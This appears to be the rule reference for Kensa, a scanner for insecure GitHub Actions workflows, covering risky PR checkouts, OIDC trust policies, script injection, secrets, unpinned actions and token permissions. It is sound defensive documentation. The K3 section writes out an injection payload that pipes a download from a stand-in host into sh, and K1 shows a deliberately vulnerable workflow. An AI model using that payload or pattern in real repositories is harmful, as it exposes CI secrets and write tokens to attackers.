# Kensa rules

Each rule has an ID (used in `# kensa:ignore K5` comments), a usual severity,
and a test corpus in `testdata/<ID>/` with files that must and must not be
flagged.

| ID | Name | Usual severity |
|---|---|---|
| [K1](#k1) | dangerous-checkout | critical |
| [K2](#k2) | oidc-broad-trust | critical |
| [K3](#k3) | script-injection | high |
| [K4](#k4) | hardcoded-secret | high |
| [K5](#k5) | unpinned-action | high |
| [K6](#k6) | excessive-permissions | medium |

---

## K1

**dangerous-checkout: a privileged workflow checks out pull request code.**

`pull_request_target`, `workflow_run` and `issue_comment` workflows run in the
base repository with its secrets and a token that can write. That is safe
while they run only the base repository's code. Checking out a pull
request's head and then running anything from it (`npm install` runs
`package.json` scripts, `make` runs the Makefile) gives the fork's author
those secrets. This is the "pwn request" pattern.

```yaml
on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@<sha>
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # K1
      - run: npm ci && npm test                           # runs the fork's code
```

Kensa flags `actions/checkout` with a PR head `ref` or `repository`,
`refs/pull/...` refs, and `gh pr checkout` / `git fetch ... pull/` in scripts.

| Severity | When |
|---|---|
| critical | `pull_request_target` or `issue_comment`, and a later step runs a command |
| high | nothing runs after the checkout; or the job is gated on a label, actor or permission check (a fork author can push new code after the check passes); or the trigger is `workflow_run` (critical only if the triggering workflow runs for forks, which Kensa cannot see) |
| info | the ref is an expression Kensa cannot resolve, such as a step output |

**Fix:** build and test pull requests with the `pull_request` trigger, which
gives fork code a read-only token and no secrets. If a privileged step is
needed (commenting results), put it in a `workflow_run` workflow that reads
artifacts as data and never runs them.

## K2

**oidc-broad-trust: an AWS role trusts GitHub OIDC tokens from too many repositories.**

With OIDC, a workflow trades a token signed by GitHub for AWS credentials. Every
GitHub user can get a validly signed token for their own repositories, so the
role's trust policy must check the token's `sub` claim, which names the
repository and the branch or environment: `repo:OWNER/REPO:ref:refs/heads/main`.

Kensa reads JSON and YAML files (raw IAM policies, CloudFormation templates,
CDK `cdk.out` output) that contain a statement allowing
`sts:AssumeRoleWithWebIdentity` for `token.actions.githubusercontent.com`.

| Severity | Condition on `sub` |
|---|---|
| critical | none at all, or a wildcard in the owner (`*`, `repo:*`, `repo:my-org*/...`) |
| medium | any repository of the owner (`repo:my-org/*`) |
| low | any branch, tag, environment or PR of one repository (`repo:my-org/app:*`) |

**Fix:**

```json
"Condition": {
  "StringEquals": {
    "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
    "token.actions.githubusercontent.com:sub": "repo:my-org/app:environment:production"
  }
}
```

Requiring a GitHub environment lets you add reviewers and branch rules to it.
Not covered yet: Terraform (`.tf`), Azure and Google Cloud federation.

## K3

**script-injection: untrusted input is pasted into a script with `${{ }}`.**

GitHub replaces `${{ ... }}` with its value *before* the shell runs. An issue
titled `"; curl https://evil.example/x | sh; echo "` becomes part of the
script. Kensa checks `run:` scripts and `actions/github-script` `script:`
inputs for values that outsiders control: issue, PR, comment, review and
discussion titles and bodies, branch names (`github.head_ref`), commit messages
and author names, wiki page names. It also catches whole objects such as
`toJSON(github.event.comment)`.

It only reports a value the workflow's triggers can carry: an issue title in
a workflow that runs only on `push` is always empty.

| Severity | Trigger |
|---|---|
| high | runs with secrets and a write token: `issues`, `issue_comment`, `pull_request_target`, `workflow_run`, `discussion*`, `gollum`, or a reusable workflow (`workflow_call`) whose caller is unknown |
| medium | `pull_request` (fork PRs get a read-only token and no secrets) or `push` |

**Fix:** pass the value through an environment variable. The shell reads it
as data:

```yaml
- env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "$TITLE"
```

## K4

**hardcoded-secret: a credential is written in the workflow file.**

| Severity | What |
|---|---|
| high | a known credential format: AWS access key IDs, GitHub tokens, Slack tokens and webhooks, Stripe live keys, Google API keys, npm tokens, private keys |
| medium | a literal value under a secret-like name in `env:` or `with:` (`API_KEY`, `password`, `token`), when it is one word of 12+ characters mixing letters and digits, with no placeholder words |

Values under `services:` and `container:` are skipped: those are passwords
for throwaway CI databases. Reports show only the first four characters.

**Fix:** revoke the credential (it stays in git history), store the new one
as an encrypted secret, and read it with `${{ secrets.NAME }}`.

## K5

**unpinned-action: an action is used by tag or branch instead of a commit SHA.**

A tag like `@v4` can be moved to new code by whoever controls the action's
repository. In March 2025 the tags of `tj-actions/changed-files` were moved to
a commit that printed CI secrets into public logs, and every workflow using
a tag ran it. A full 40-character commit SHA cannot be moved.

| Severity | What |
|---|---|
| high | a third-party action or reusable workflow by tag or branch, or with no version |
| medium | GitHub's own action (`actions/*`, `github/*`) by branch; a `docker://` image by tag |
| low | GitHub's own action by tag |

**Fix:** `uses: owner/action@<full SHA> # v4.2.2`. Dependabot and Renovate
update SHA pins and keep the comment in step.

## K6

**excessive-permissions: the GITHUB_TOKEN has more permissions than needed.**

Every job gets a `GITHUB_TOKEN`. Without a `permissions:` block it gets the
repository's default, which is write access to everything for repositories
created before February 2023 and in many organizations. When a step is
compromised (K3, K5), the token's permissions are what the attacker gets.

| Severity | What |
|---|---|
| medium | `permissions: write-all` on the workflow or a job |
| low | no `permissions:` at the top and some jobs without their own (reported once per file; it depends on a repository setting Kensa cannot see) |

**Fix:**

```yaml
permissions:
  contents: read   # at the top; widen per job only where needed
```

---

## Ignoring a finding

Put `kensa:ignore` with the rule IDs on the flagged line or the line above it.
Without IDs, it ignores every rule on that line.

```yaml
- uses: actions/setup-node@v4 # kensa:ignore K5 (GitHub's own action, updated by Dependabot)
```
